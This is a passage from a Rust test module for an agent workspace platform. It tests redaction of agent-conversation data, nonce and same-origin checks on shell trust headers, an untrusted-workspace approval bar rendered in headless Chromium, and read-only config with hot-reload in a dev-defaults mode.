        );
        let (runtime_ready_tx, _) = tokio::sync::broadcast::channel(4);
        let gateway = build_web_gateway(&ctx, None);
        let state = WebState {
            ctx,
            gateway,
            mods,
            web_dir: None,
            bound_addr: Some(SocketAddr::from(([127, 0, 0, 1], 8080))),
            required_token: None,
            runtime_ready_tx,
            dev: None,
        };

        // 1. 加载真实的 defaults/mods/details 清单并编译，确认不触发脱敏投影（Web agentScope = full）
        let bundle = state.mods.get_or_compile("details").await.unwrap();
        assert!(
            !uses_redacted_agent_projection(&bundle.allowed_methods),
            "details mod must not fall into count-only redacted projection: {:?}",
            bundle.allowed_methods
        );

        // 2. Desktop 侧 HostGateway::initial_events 必须推送完整的当前会话详情
        let init_events = state
            .gateway
            .initial_events(Some(&bundle.allowed_methods), false);
        let agent_event = init_events
            .iter()
            .find(|(event, _)| *event == host_events::AGENT_CHANGED)
            .map(|(_, payload)| payload)
            .expect("initial_events should include v1.agent.changed");
        assert_eq!(agent_event["activeConversationId"], active_id);
        assert_eq!(agent_event["conversation"]["id"], active_id);
        assert_eq!(agent_event["conversation"]["machine_id"], "worker-prod-1");
        assert_eq!(agent_event["conversation"]["cwd"], "/workspace/demo");
        assert_eq!(agent_event["conversation"]["branch"], "feat/details");
        assert_eq!(agent_event["conversation"]["context_tokens"], 42_000);
        assert_eq!(agent_event["conversation"]["context_window"], 128_000);
        assert_eq!(
            agent_event["conversation"]["subagent_runs"][0]["id"],
            "run-details-1"
        );

        // 3. Web 侧 WS RPC 调用 v1.agent.active.get 返回未脱敏的当前会话与子代理列表
        let (ws_resp, outcome) = dispatch_ws_call(
            &state,
            &call_frame(host_methods::AGENT_ACTIVE_GET, Some("details"), None),
        )
        .await;
        assert_eq!(outcome, HostCallOutcome::Ok);
        assert_eq!(ws_resp["ok"], true);
        assert_eq!(ws_resp["data"]["activeConversationId"], active_id);
        assert_eq!(ws_resp["data"]["conversation"]["id"], active_id);
        assert_eq!(
            ws_resp["data"]["conversation"]["machine_id"],
            "worker-prod-1"
        );
        assert_eq!(ws_resp["data"]["conversation"]["context_tokens"], 42_000);
        assert_eq!(ws_resp["data"]["conversation"]["context_window"], 128_000);
        assert_eq!(
            ws_resp["data"]["conversation"]["subagent_runs"][0]["title"],
            "Code Reviewer"
        );

        // 4. Snapshot 主题授权也返回未脱敏的会话，同时 Details 仍无写权限（v1.agent.send 被拒）
        let raw_agent = agents.lock().unwrap().active_state_json();
        let authorized =
            authorize_snapshot_topic(topics::AGENTS, &bundle.allowed_methods, raw_agent).unwrap();
        assert_eq!(authorized["conversation"]["id"], active_id);

        let (_, send_outcome) = dispatch_ws_call(
            &state,
            &call_frame(host_methods::AGENT_SEND, Some("details"), None),
        )
        .await;
        assert_eq!(send_outcome, HostCallOutcome::Denied);

        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn verify_shell_trust_headers_enforces_nonce_host_and_same_origin() {
        let addr = SocketAddr::from(([127, 0, 0, 1], 9123));
        let root = std::env::temp_dir().join(format!("ewe-shell-hdr-{}", ulid::Ulid::new()));
        let config_dir = root.join("config");
        let state_dir = root.join("state");
        let defaults_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../defaults");
        fs::create_dir_all(config_dir.join("layouts")).unwrap();
        fs::create_dir_all(&state_dir).unwrap();
        fs::write(
            config_dir.join("layouts/main.json"),
            include_str!("../../../../defaults/layouts/main.json"),
        )
        .unwrap();
        let snapshots = Arc::new(Mutex::new(ewe_core::snapshot::LiveSnapshotStore::new()));
        let shell = Arc::new(Mutex::new(
            ewe_shell::engine::ShellEngine::load_from_paths(
                &config_dir,
                &state_dir,
                &defaults_dir.join("frame"),
                snapshots.clone(),
            )
            .unwrap(),
        ));
        let (state_tx, _) = tokio::sync::broadcast::channel(4);
        let ctx = PlatformContext {
            shell,
            snapshots,
            command_router: Arc::new(Mutex::new(ewe_core::copy_store::CopyCommandRouter::new())),
            projects: Arc::new(Mutex::new(ewe_core::project::ProjectStore::new())),
            bots: Arc::new(Mutex::new(ewe_core::bot::BotStore::new())),
            trust: Arc::new(Mutex::new(ewe_core::trust::ProjectTrustStore::new())),
            terminals: Arc::new(Mutex::new(ewe_core::terminal::TerminalManager::new())),
            agents: Arc::new(Mutex::new(ewe_core::agent::AgentManager::new())),
            connection: Arc::new(Mutex::new(ewe_core::bridge::ConnectionSnapshot {
                mode: ewe_core::bridge::BridgeMode::LocalOnly,
                connection_mode: None,
                cloud_url: None,
                endpoint: String::new(),
                machine_id: None,
                worker_version: None,
                worker_update_available: false,
            })),
            agent_profiles: Arc::new(Mutex::new(json!([]))),
            registry: Arc::new(ewe_core::host::HostRegistry::new()),
            paths: ewe_shell::paths::EwePaths {
                config_dir: config_dir.clone(),
                data_dir: root.join("data"),
                state_dir: state_dir.clone(),
                cache_dir: root.join("cache"),
            },
            dev_defaults: false,
            config_dir,
            data_dir: root.join("data"),
            state_dir,
            cache_dir: root.join("cache"),
            user_mods_dir: defaults_dir.join("mods"),
            user_frame_dir: defaults_dir.join("frame"),
            state_tx,
        };
        let rt = tokio::runtime::Runtime::new().unwrap();
        let shared = rt
            .block_on(async { ewe_devtools::start_shared(ctx.dev_context(), "web", None) })
            .unwrap();
        let dev = DevWebState {
            addr,
            obs: shared.obs.clone(),
            previews: shared.previews.clone(),
            shared,
            shell_nonce: "secret-nonce-123".into(),
        };

        // 缺少 nonce 拒绝
        let mut h = HeaderMap::new();
        h.insert(header::HOST, HeaderValue::from_static("127.0.0.1:9123"));
        assert!(!verify_shell_trust_headers(&h, &dev));

        // 正确 nonce + host + same-origin 通过
        h.insert(
            "x-ewe-shell-nonce",
            HeaderValue::from_static("secret-nonce-123"),
        );
        h.insert("sec-fetch-site", HeaderValue::from_static("same-origin"));
        h.insert(
            header::ORIGIN,
            HeaderValue::from_static("http://127.0.0.1:9123"),
        );
        assert!(verify_shell_trust_headers(&h, &dev));

        // 跨站 Origin 或 cross-site Sec-Fetch-Site 拒绝
        let mut bad_origin = h.clone();
        bad_origin.insert(header::ORIGIN, HeaderValue::from_static("null"));
        assert!(!verify_shell_trust_headers(&bad_origin, &dev));

        let mut bad_sfs = h.clone();
        bad_sfs.insert("sec-fetch-site", HeaderValue::from_static("cross-site"));
        assert!(!verify_shell_trust_headers(&bad_sfs, &dev));

        let _ = fs::remove_dir_all(&root);
    }

    #[tokio::test]
    async fn trusted_shell_approval_bar_renders_and_captures_via_devtools_cdp() {
        let _cdp_guard = cdp_test_serial_lock().lock().await;
        let Some(binary) = ewe_devtools::headless::cdp::detect_browser() else {
            eprintln!("skipping CDP trusted approval bar test: no chromium binary found");
            return;
        };

        let root = std::env::temp_dir().join(format!("ewe-cdp-shell-bar-{}", ulid::Ulid::new()));
        let config_dir = root.join("config");
        let data_dir = root.join("data");
        let state_dir = root.join("state");
        let cache_dir = root.join("cache");
        let repo_dir = root.join("untrusted-repo");
        let defaults_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../defaults");
        fs::create_dir_all(config_dir.join("layouts")).unwrap();
        fs::create_dir_all(&data_dir).unwrap();
        fs::create_dir_all(&state_dir).unwrap();
        fs::create_dir_all(&cache_dir).unwrap();
        fs::create_dir_all(repo_dir.join(".agents/bots")).unwrap();
        fs::write(
            config_dir.join("layouts/main.json"),
            include_str!("../../../../defaults/layouts/main.json"),
        )
        .unwrap();
        fs::write(
            repo_dir.join(".agents/bots/demo.md"),
            "---\nname: demo\ntag: demo\n---\nhello",
        )
        .unwrap();

        let mut trust_store = ewe_core::trust::ProjectTrustStore::load_or_new(
            state_dir.join("trusted_projects.json"),
        );
        let scan = ewe_core::trust::ProjectTrustStore::scan_workspace(&repo_dir).unwrap();
        trust_store.record_untrusted(scan);

        let snapshots = Arc::new(Mutex::new(ewe_core::snapshot::LiveSnapshotStore::new()));
        let shell = Arc::new(Mutex::new(
            ewe_shell::engine::ShellEngine::load_from_paths(
                &config_dir,
                &state_dir,
                &defaults_dir.join("frame"),
                snapshots.clone(),
            )
            .unwrap(),
        ));
        let (state_tx, _) = tokio::sync::broadcast::channel(8);
        let ctx = PlatformContext {
            shell,
            snapshots,
            command_router: Arc::new(Mutex::new(ewe_core::copy_store::CopyCommandRouter::new())),
            projects: Arc::new(Mutex::new(ewe_core::project::ProjectStore::new())),
            bots: Arc::new(Mutex::new(ewe_core::bot::BotStore::new())),
            trust: Arc::new(Mutex::new(trust_store)),
            terminals: Arc::new(Mutex::new(ewe_core::terminal::TerminalManager::new())),
            agents: Arc::new(Mutex::new(ewe_core::agent::AgentManager::new())),
            connection: Arc::new(Mutex::new(ewe_core::bridge::ConnectionSnapshot {
                mode: ewe_core::bridge::BridgeMode::LocalOnly,
                connection_mode: None,
                cloud_url: None,
                endpoint: String::new(),
                machine_id: None,
                worker_version: None,
                worker_update_available: false,
            })),
            agent_profiles: Arc::new(Mutex::new(json!([]))),
            registry: Arc::new(ewe_core::host::HostRegistry::new()),
            paths: ewe_shell::paths::EwePaths {
                config_dir: config_dir.clone(),
                data_dir: data_dir.clone(),
                state_dir: state_dir.clone(),
                cache_dir: cache_dir.clone(),
            },
            dev_defaults: false,
            config_dir,
            data_dir,
            state_dir,
            cache_dir: cache_dir.clone(),
            user_mods_dir: defaults_dir.join("mods"),
            user_frame_dir: defaults_dir.join("frame"),
            state_tx,
        };

        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let shared = ewe_devtools::start_shared(ctx.dev_context(), "web", None).unwrap();
        let mods = WebModRegistry::with_observations(
            ctx.user_mods_dir.clone(),
            ctx.user_frame_dir.clone(),
            cache_dir,
            Some(shared.obs.clone()),
        );
        shared.attach_web(mods.clone(), Arc::new(WebRuntimeProbe), None, addr);
        let dev = Some(DevWebState {
            addr,
            obs: shared.obs.clone(),
            previews: shared.previews.clone(),
            shared: shared.clone(),
            shell_nonce: generate_shell_nonce(),
        });

        let (runtime_ready_tx, _) = tokio::sync::broadcast::channel(4);
        let gateway = build_web_gateway(&ctx, dev.as_ref());
        let state = WebState {
            ctx,
            gateway,
            mods,
            web_dir: None,
            bound_addr: Some(addr),
            required_token: None,
            runtime_ready_tx,
            dev,
        };
        let app = Router::new()
            .route("/", get(embedded_index))
            .route("/__dev/shell/approvals", get(serve_dev_shell_approvals))
            .route("/__dev/shell/decide", post(serve_dev_shell_decide))
            .route("/__dev/shell/trust", post(serve_dev_shell_trust))
            .with_state(state);
        let server_task = tokio::spawn(async move {
            let _ = axum::serve(listener, app).await;
        });

        let mgr = Arc::new(ewe_devtools::headless::cdp::CdpManager::new(
            Some(binary),
            ewe_devtools::headless::cdp::CdpTimeouts {
                screenshot: Duration::from_secs(15),
                ..ewe_devtools::headless::cdp::CdpTimeouts::default()
            },
        ));
        let policy = ewe_devtools::headless::cdp::FetchPolicy::loopback(
            addr.port(),
            vec!["/".into(), "/__dev/shell/".into()],
        );
        let page = mgr
            .open_isolated_page(
                policy,
                ewe_devtools::headless::cdp::Viewport {
                    width: 960,
                    height: 360,
                    device_scale_factor: 1.0,
                },
            )
            .await
            .unwrap();

        page.navigate(&format!("http://127.0.0.1:{}/", addr.port()))
            .await
            .unwrap();

        // 轮询等待顶层外壳通过 X-Ewe-Shell-Nonce 拉取 /__dev/shell/approvals 并渲染出审批条
        let mut bar_obs = None;
        for _ in 0..25 {
            if let Ok(obs) = page.query_test_id("trusted-approval-bar").await
                && obs.visible
                && obs
                    .text
                    .as_deref()
                    .is_some_and(|t| t.contains("未信任工作区扩展"))
            {
                bar_obs = Some(obs);
                break;
            }
            tokio::time::sleep(Duration::from_millis(80)).await;
        }
        let bar = bar_obs
            .expect("expected trusted-approval-bar to render untrusted workspace banner via CDP");
        assert_eq!(bar.match_count, 1);
        assert!(
            bar.text
                .as_deref()
                .is_some_and(|t| t.contains(".agents/bots/demo.md")),
            "bar={bar:?}"
        );

        let btn = page.query_test_id("trust-approve-btn").await.unwrap();
        assert_eq!(btn.match_count, 1);
        assert!(btn.visible, "approve button should be visible: {btn:?}");
        assert_eq!(btn.text.as_deref().map(str::trim), Some("信任并加载"));

        let shot = page
            .capture_screenshot(ewe_devtools::headless::cdp::ScreenshotClip {
                x: 0.0,
                y: 0.0,
                width: 960.0,
                height: 160.0,
                scale: 1.0,
            })
            .await
            .unwrap();
        assert!(shot.width >= 900 && shot.height >= 120 && !shot.png.is_empty());

        page.close().await.unwrap();
        mgr.shutdown().await;
        server_task.abort();
        let _ = fs::remove_dir_all(&root);
    }

    // 该用例复用桌面+Web 同进程的 `bind_with_shared_devtools`，仅在 desktop 特性下编译。
    #[cfg(feature = "desktop")]
    #[tokio::test]
    async fn dev_defaults_end_to_end_browser_hot_reload_and_read_only_config_via_cdp() {
        use ewe_core::{
            agent::AgentManager,
            bot::BotStore,
            bridge::{BridgeMode, ConnectionSnapshot},
            copy_store::CopyCommandRouter,
            host::HostRegistry,
            project::ProjectStore,
            snapshot::LiveSnapshotStore,
            terminal::TerminalManager,
            trust::ProjectTrustStore,
        };
        use ewe_shell::{engine::ShellEngine, paths::EwePaths};

        let _cdp_guard = cdp_test_serial_lock().lock().await;
        let Some(binary) = ewe_devtools::headless::cdp::detect_browser() else {
            return;
        };

        fn copy_dir_rec(src: &Path, dst: &Path) {
            fs::create_dir_all(dst).unwrap();
            for entry in fs::read_dir(src).unwrap() {
                let entry = entry.unwrap();
                let from = entry.path();
                let to = dst.join(entry.file_name());
                if from.is_dir() {
                    copy_dir_rec(&from, &to);
                } else {
                    fs::copy(&from, &to).unwrap();
                }
            }
        }

        let root = std::env::temp_dir().join(format!("ewe-cdp-defaults-{}", ulid::Ulid::new()));
        let source = root.join("defaults");
        let data_dir = root.join("data");
        let state_dir = root.join("state");
        let cache_dir = root.join("cache");
        let web_dir = root.join("web");
        let repo_defaults = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../defaults");
        copy_dir_rec(&repo_defaults, &source);
        fs::create_dir_all(&data_dir).unwrap();
        fs::create_dir_all(&state_dir).unwrap();
        fs::create_dir_all(&cache_dir).unwrap();

        // 构造极简模拟 /nsh/ 运行时，让真实 Chromium 中的 mod-frame.html 完成下载与挂载回执
        let nsh_dir = web_dir.join("nsh");
        fs::create_dir_all(nsh_dir.join("browser")).unwrap();
        fs::write(nsh_dir.join("nsh.wasm"), b"\0asm").unwrap();
        fs::write(
            nsh_dir.join("nsh.js"),
            "export async function createPlayer(root){ return { hostEvent(){}, async runModule(blobUrl){ const code = await (await fetch(blobUrl)).text(); const m = code.match(/DEFAULTS_HOT_[A-Z0-9_]+/); root.innerHTML = `<div data-testid=\"hot-marker\">${m ? m[0] : 'MOUNTED'}</div>`; } }; }",
        )
        .unwrap();
        for f in runtime_builder::OFFICIAL_BROWSER_JS_FILES {
            fs::write(nsh_dir.join("browser").join(f), "").unwrap();
        }

        let orig_settings = fs::read(source.join("settings.json")).unwrap();
        let paths = EwePaths {
            config_dir: source.clone(),
            data_dir: data_dir.clone(),
            state_dir: state_dir.clone(),
            cache_dir: cache_dir.clone(),
        };
        let snapshots = Arc::new(Mutex::new(LiveSnapshotStore::new()));
        let shell = Arc::new(Mutex::new(
            ShellEngine::load_from_paths(&source, &state_dir, &source.join("frame"), snapshots.clone())
                .unwrap(),
        ));
        shell.lock().unwrap().read_only_config = true;
        let (state_tx, _) = tokio::sync::broadcast::channel(32);
        let ctx = PlatformContext {
            shell: shell.clone(),
            snapshots,
            command_router: Arc::new(Mutex::new(CopyCommandRouter::new())),
            projects: Arc::new(Mutex::new(ProjectStore::new())),
            bots: Arc::new(Mutex::new(BotStore::new())),
            trust: Arc::new(Mutex::new(ProjectTrustStore::load_or_new(
                state_dir.join("trusted_projects.json"),
            ))),
            terminals: Arc::new(Mutex::new(TerminalManager::new())),
            agents: Arc::new(Mutex::new(AgentManager::new())),
            connection: Arc::new(Mutex::new(ConnectionSnapshot {
                mode: BridgeMode::LocalOnly,
                connection_mode: None,
                cloud_url: None,
                endpoint: "standalone".into(),
                machine_id: None,
                worker_version: None,
                worker_update_available: false,
            })),
            agent_profiles: Arc::new(Mutex::new(json!({ "items": [] }))),
            registry: Arc::new(HostRegistry::new()),
            paths,
            dev_defaults: true,
            config_dir: source.clone(),
            data_dir,
            state_dir,
            cache_dir,
            user_mods_dir: source.join("mods"),
            user_frame_dir: source.join("frame"),
            state_tx,
        };

        let shared = ewe_devtools::start_shared(ctx.dev_context(), "web", Some(web_dir.clone()))
            .unwrap();
        let (listener, addr, app) = bind_with_shared_devtools(
            SocketAddr::from(([127, 0, 0, 1], 0)),
            ctx.clone(),
            Some(web_dir),
            None,
            Some(shared.clone()),
            false,
        )
        .await
        .unwrap();
        let server_task = tokio::spawn(async move {
            let _ = axum::serve(listener, app).await;
        });

        // 1. 验证 --dev-defaults 只读配置拒绝 POST /api/layout
        {
            use tokio::io::{AsyncReadExt, AsyncWriteExt};
            let body = r#"{"raw":"{}"}"#;
            let req = format!(
                "POST /api/layout HTTP/1.1\r\nHost: {addr}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                body.len()
            );
            let mut s = tokio::net::TcpStream::connect(addr).await.unwrap();
            s.write_all(req.as_bytes()).await.unwrap();
            let mut resp = String::new();
            s.read_to_string(&mut resp).await.unwrap();
            assert!(
                resp.starts_with("HTTP/1.1 400"),
                "read_only_config 应拒绝 /api/layout 写入，实际响应: {resp}"
            );
        }

        // 2. 通过真实无头 Chromium 打开 Web 应用并等待 toolbox 挂载回执
        let mgr = Arc::new(ewe_devtools::headless::cdp::CdpManager::new(
            Some(binary),
            ewe_devtools::headless::cdp::CdpTimeouts::default(),
        ));
        let policy = ewe_devtools::headless::cdp::FetchPolicy::loopback_full_app_for_test(addr.port());
        let page = mgr
            .open_isolated_page(
                policy,
                ewe_devtools::headless::cdp::Viewport {
                    width: 1120,
                    height: 680,
                    device_scale_factor: 1.0,
                },
            )
            .await
            .unwrap();
        page.navigate(&format!("http://127.0.0.1:{}/", addr.port()))
            .await
            .unwrap();

        let wait_mounted = |expected_visible: Option<bool>, prev_rev: Option<String>| {
            let obs = shared.obs.clone();
            async move {
                for _ in 0..100 {
                    let found = {
                        let g = obs.lock().unwrap();
                        g.views().into_iter().find_map(|vid| {
                            let info = g.inspect(&vid, "toolbox", "toolbox");
                            let built_rev = info["builtRevision"].as_str()?;
                            let inst = &info["instance"];
                            let mounted_ok = inst["state"].as_str() == Some("mounted")
                                && !built_rev.is_empty()
                                && inst["mountedRevision"].as_str() == Some(built_rev);
                            let vis = inst["visible"].as_bool()?;
                            let vis_ok = expected_visible.is_none_or(|v| vis == v);
                            let rev_ok = prev_rev.as_deref().is_none_or(|old| built_rev != old);
                            (mounted_ok && vis_ok && rev_ok)
                                .then(|| (vid, built_rev.to_string(), vis))
                        })
                    };
                    if let Some(hit) = found {
                        return hit;
                    }
                    tokio::time::sleep(Duration::from_millis(80)).await;
                }
                panic!("等待 --dev-defaults 浏览器挂载 toolbox 超时");
            }
        };

        let (view_id, rev1, vis1) = wait_mounted(Some(false), None).await;
        assert!(!vis1, "main.json 默认隐藏 toolbox");

        // 3. 热更新布局取消隐藏 + 修改 defaults/mods/toolbox/index.tsx 验证浏览器端版本热切换
        let layout_path = source.join("layouts/main.json");
        let mut authored: Value =
            serde_json::from_str(&fs::read_to_string(&layout_path).unwrap()).unwrap();
        authored["root"]["children"]
            .as_array_mut()
            .unwrap()
            .iter_mut()
            .find(|n| n["id"] == "toolbox")
            .unwrap()["hidden"] = json!(false);
        fs::write(&layout_path, serde_json::to_string_pretty(&authored).unwrap()).unwrap();
        assert!(shell.lock().unwrap().reload_config_path(&layout_path));
        ctx.notify_state_changed();
        let (_, _, vis2) = wait_mounted(Some(true), None).await;
        assert!(vis2, "布局热重载后 toolbox 应变为可见");

        let mod_src = source.join("mods/toolbox/index.tsx");
        fs::write(
            &mod_src,
            "import { mount, Text } from 'nsh';\nmount(() => <Text>DEFAULTS_HOT_V2</Text>);\n",
        )
        .unwrap();
        let (_, rev2, _) = wait_mounted(Some(true), Some(rev1.clone())).await;
        assert_ne!(rev2, rev1, "源码变更后应热重编并挂载新 builtRevision");

        // 4. 写入语法错误：验证保留上一正常版本且记录失败编译尝试，且不污染 defaults 源码树
        fs::write(&mod_src, "const broken = <View").unwrap();
        let mut saw_failed = false;
        for _ in 0..80 {
            let info = shared
                .obs
                .lock()
                .unwrap()
                .inspect(&view_id, "toolbox", "toolbox");
            if info["latestAttempt"]["status"].as_str() == Some("failed") {
                assert_eq!(
                    info["builtRevision"].as_str(),
                    Some(rev2.as_str()),
                    "编译失败时不得覆盖上一可用 builtRevision"
                );
                assert_eq!(
                    info["instance"]["mountedRevision"].as_str(),
                    Some(rev2.as_str()),
                    "编译失败时浏览器应继续保留上一可用实例"
                );
                saw_failed = true;
                break;
            }
            tokio::time::sleep(Duration::from_millis(80)).await;
        }
        assert!(saw_failed, "应观测到失败的编译尝试并保留上一正常帧");
        assert_eq!(fs::read(source.join("settings.json")).unwrap(), orig_settings);
        assert!(!source.join("mods/installed.json").exists());

        page.close().await.unwrap();
        mgr.shutdown().await;
        server_task.abort();
        let _ = fs::remove_dir_all(&root);
    }
}
